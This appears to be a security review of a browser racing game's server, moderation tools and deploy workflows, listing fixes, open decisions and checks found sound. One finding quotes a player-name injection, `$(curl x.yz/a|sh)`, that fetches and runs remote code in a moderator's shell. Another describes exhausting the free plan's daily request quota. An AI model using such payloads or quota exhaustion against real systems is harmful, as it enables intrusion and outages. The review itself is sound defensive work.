# Security review, 2026-12-07

A by-hand review of the server (`server/src/`), the game's handling of other players' data (rooms, leaderboards,
accounts, presets), the moderation tools and the GitHub workflows, done on a branch from before the server audit that
reached `main` in December (the F-numbered commits, `hanno/audit-server`). Every finding was reproduced on a local
server before it was fixed; nothing was run against the live site or the test site.

## Fixed in this pull request (still open on main)

| Severity | What was wrong | Fix |
|---|---|---|
| High | **A player's name could run commands on the moderator's computer.** Names may hold `$`, `(` and `)` (`NAMES.tidy` keeps them; `$(curl x.yz/a\|sh)` passes `NAMES.bad`). `tools/moderate.js` and `tools/reset_password.js` printed SQL to paste into `wrangler d1 execute --command "<SQL>"`, and inside double quotes the shell runs `$(...)`: moderating that player ran the command. Reproduced with a harmless `$(echo ...)`. | The tools write the SQL to a private temp file (`tools/sqlfile.js`, mode 600) and print a `--file` command; the SQL never passes through a shell. Tested: every operation (`find`, `remove`, `penalty`, `notice`, `ban`, `unban`) prints a file command, and wrangler runs the file against a local database. |
| Low | The deploy jobs left the job's GitHub token in `.git/config` on the runner beside the Cloudflare key. | `persist-credentials: false` on their checkouts (they never push; the artifact download passes its own token). |
| Low | `security_test.js` "a flood is put out" failed on a local server: the room takes ~2 s to read 4000 messages, the test waited 0.8 s. | It waits until the socket closes, up to 4 s. |

## Found here, already fixed on main by the December audit

The test site planting a session cookie on the live site (`workers.dev` is a public suffix; now `__Host-qg_session`),
made-up device ids filling the database's daily writes through `/api/health` (F3), made-up accounts filling the ghost
room (F5), a stranger taking over a race as its host, private rooms that strangers shared (now three words), every
`/api/room` call being a Durable Object request (now cached), changing the password without the old one (F10), sign-in
lockout (F8), addresses kept forever (`sweep.js`).

## Still open: needs a decision

| Severity | What | Options |
|---|---|---|
| Medium | **On the free plan, the daily limits can be used up on purpose.** Per-address ceilings stay high for universities: one address may send 15,000 x 50 room messages a minute (`RL_MSG`), and 20 messages are one Durable Object request of the 100,000 a day, so online racing could be stopped for the day in minutes. | Workers Paid ($5 a month: monthly allowances, no daily cutoff) with a billing alert; or lower per-address ceilings. |
| Low | `wrangler` 4.162.0 brings `ws` with a known memory bug (GHSA-37g9-w4hg-h9qr). Only the local dev server uses it, never the live site. | Update wrangler (4.171.0 or later) in a pull request of its own. |
| Info | Not checkable without admin access: that the GitHub environments `production` and `staging` allow only `main`, and what the Cloudflare tokens may do. | Settings, Environments: both "Selected branches: main". A staging token of its own, limited to the `rally-staging` Worker and its database. |

## Checked and found sound

Every database query is parameterised; others' names, rooms, stages and presets are shown with `textContent`; posts and
room joins need the site's own `Origin` and a JSON body; a host's physics only touch the Physics and Car sliders and are
clamped (`TUNE.set`); presence is sanitised on the server and checked in the game; passwords are stretched in the
browser (PBKDF2, 200,000 rounds) and stored salted; session tokens are stored hashed; the stats key is compared in
constant time; three.js is pinned by an integrity hash (it matches the npm build of r128); the test site's deploy runs
only main's workflow and takes files, not commands, from the push.
